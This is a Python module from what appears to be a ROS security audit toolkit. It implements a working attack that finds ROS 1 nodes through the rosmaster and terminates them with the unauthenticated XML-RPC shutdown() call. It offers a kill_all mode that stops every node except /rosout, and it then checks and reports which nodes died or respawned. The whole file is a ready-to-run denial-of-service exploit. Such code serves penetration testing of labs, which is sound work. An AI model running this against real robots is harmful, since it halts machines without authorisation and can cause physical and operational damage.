"""ros1_node_kill: remotely terminate ROS 1 nodes through the node XML-RPC API's
shutdown() method.

The ROS 1 node API (slave API) exposes shutdown(caller_id, msg) WITHOUT
authentication. Any host on the network that knows a node's XML-RPC URI (which
can be obtained from the rosmaster through lookupNode) can terminate it. The
rosmaster also does not authenticate lookupNode, making the attack anonymous
end to end: enumerate → resolve URI → shutdown.

Modes:
  - target_node present → terminate only that node.
  - target_node absent  → kill_all mode: terminate every graph node except
    protected nodes (e.g. /rosout), which are ROS infrastructure."""
from __future__ import annotations

import json
import time

from rosario_contracts import (
    AttackModule,
    AuditReportSchema,
    Finding,
    Severity,
    TargetParams,
    xmlrpc_proxy,
)

CALLER_ID = "/rosario_node_kill"

# Nodes that are NOT killed in kill_all mode (infrastructure, not useful targets).
_PROTECTED_NODES = {"/rosout"}


def _node_names(state) -> set[str]:
    """Extract the set of node names from a getSystemState() response."""
    names: set[str] = set()
    for topic_list in state:  # [publishers, subscribers, services]
        for _resource, nodes in topic_list:
            for n in nodes:
                names.add(n)
    return names


class ROS1NodeKillModule(AttackModule):
    MODULE_NAME = "ros1_node_kill"
    ROS_VERSION = "1"
    PHASE = "exploit"
    DEFAULT_DURATION = 10
    DESCRIPTION = (
        "Remotely terminates ROS 1 nodes via the node XML-RPC API shutdown(), "
        "without authentication. Without target_node, kill_all mode is enabled (all "
        "non-core nodes in the graph)."
    )
    REQUIRED_PARAMS: list[str] = []
    OPTIONAL_PARAMS = ["target_node"]

    def validate_params(self, params: TargetParams) -> None:
        if not params.master_uri:
            raise ValueError("Required parameter 'master_uri'")

    def run(self, params: TargetParams) -> AuditReportSchema:
        master = xmlrpc_proxy(params.master_uri)
        self.log.info(f"Connecting to rosmaster at {params.master_uri}")

        try:
            code, msg, state = master.getSystemState(CALLER_ID)
        except Exception as e:
            raise ConnectionError(f"Could not connect to rosmaster: {e}")
        if code != 1:
            raise RuntimeError(f"getSystemState returned code {code}: {msg}")

        all_nodes = _node_names(state)

        if params.target_node:
            targets = [params.target_node]
            if params.target_node not in all_nodes:
                self.log.warning(
                    f"'{params.target_node}' is not listed in the current graph; attempting anyway."
                )
        else:
            targets = sorted(all_nodes - _PROTECTED_NODES)
            self.log.warning(f"kill_all mode: {len(targets)} target node(s) (excluded {sorted(_PROTECTED_NODES)})")

        if not targets:
            return AuditReportSchema(
                session_id=params.audit_session_id, module_name=self.MODULE_NAME,
                severity=Severity.INFO,
                summary="No target nodes (graph is empty or contains only protected nodes).",
                findings=[], success=True,
            )

        results: dict[str, str] = {}
        for node in targets:
            try:
                c2, _, node_uri = master.lookupNode(CALLER_ID, node)
                if c2 != 1 or not node_uri:
                    results[node] = "no-uri"
                    self.log.warning(f"Could not resolve URI for '{node}' (lookupNode code={c2})")
                    continue
                proxy = xmlrpc_proxy(node_uri)
                sc, smsg, _ = proxy.shutdown(CALLER_ID, "ROSario audit shutdown")
                results[node] = "ok" if sc == 1 else f"rc={sc}:{smsg}"
                self.log.info(f"shutdown('{node}') @ {node_uri} → {results[node]}")
            except Exception as e:
                # A connection exception after shutdown usually means that
                # the node has already exited (its XML-RPC server closed). Do not treat it
                # as a failure: verify it below against getSystemState.
                results[node] = f"exc:{type(e).__name__}"
                self.log.info(f"shutdown('{node}') raised {type(e).__name__} (possibly because the node exited)")

        # Verification: query the graph again and check which nodes disappeared.
        try:
            _, _, state2 = master.getSystemState(CALLER_ID)
            survivors = _node_names(state2)
        except Exception:
            survivors = set()

        # Second verification after a short wait: if the node runs in a
        # container with an automatic restart policy (e.g.
        # `ros1-zombie-bot` from the lab), Docker respawns it within seconds —
        # the first (immediate) verification may report "confirmed"
        # which is technically true but misleading, because the user sees the node
        # publishing again shortly after. Detect and report it explicitly
        # instead of hiding it.
        respawned: set[str] = set()
        gone_now = {n for n in targets if n in all_nodes and n not in survivors}
        if gone_now:
            time.sleep(4)
            try:
                _, _, state3 = master.getSystemState(CALLER_ID)
                survivors_later = _node_names(state3)
                respawned = gone_now & survivors_later
            except Exception:
                pass

        findings: list[Finding] = []
        killed_confirmed: list[str] = []
        for node in targets:
            was_present = node in all_nodes
            gone = was_present and node not in survivors
            if gone and node in respawned:
                title = f"Node terminated but reappeared (automatic respawn): {node}"
                desc = ("Unauthenticated shutdown() was invoked and the node disappeared from the graph — "
                        "the original process termination is confirmed. But it reappeared ~4s later: "
                        "the node (or its container) restarts automatically, so the effect is not "
                        "persistent. The attack itself worked; the outage did not persist.")
                sev, conf = Severity.CRITICAL, "confirmed"
                killed_confirmed.append(node)
            elif gone:
                killed_confirmed.append(node)
                title = f"Node terminated: {node}"
                desc = ("Unauthenticated shutdown() was invoked through this node's XML-RPC API. "
                        "The node no longer appears in the rosmaster graph: termination confirmed.")
                sev, conf = Severity.CRITICAL, "confirmed"
            elif not was_present:
                title = f"Target node not found: {node}"
                desc = ("The node was not listed in the rosmaster graph when the attack started, so "
                        "it could not be terminated. Check the node name.")
                sev, conf = Severity.INFO, "potential"
            else:
                title = f"shutdown sent to {node} (effect not confirmed)"
                desc = ("Unauthenticated shutdown() was invoked, but the node is still registered in the "
                        "master: shutdown may have had no effect (node respawned or URI unreachable).")
                sev, conf = Severity.MEDIUM, "potential"
            evidence = f"shutdown result: {results.get(node)} | present before: {was_present} | present after: {node in survivors}"
            if node in respawned:
                evidence += " | reappeared ~4s later (automatic respawn)"
            findings.append(
                Finding(
                    title=title,
                    description=desc,
                    evidence=evidence,
                    severity=sev,
                    confidence=conf,
                )
            )

        _order = [Severity.INFO, Severity.LOW, Severity.MEDIUM, Severity.HIGH, Severity.CRITICAL]
        severity = max((f.severity for f in findings), key=_order.index, default=Severity.INFO)
        self.log.success(
            f"node_kill complete: {len(killed_confirmed)}/{len(targets)} node(s) terminated (confirmed)."
        )

        return AuditReportSchema(
            session_id=params.audit_session_id,
            module_name=self.MODULE_NAME,
            severity=severity,
            summary=(
                f"Unauthenticated XML-RPC shutdown() against {len(targets)} node(s): "
                f"{len(killed_confirmed)} terminated (confirmed)."
            ),
            findings=findings,
            raw_output=json.dumps(
                {"targets": targets, "results": results, "killed_confirmed": killed_confirmed},
                indent=2, ensure_ascii=False,
            ),
            success=True,
        )
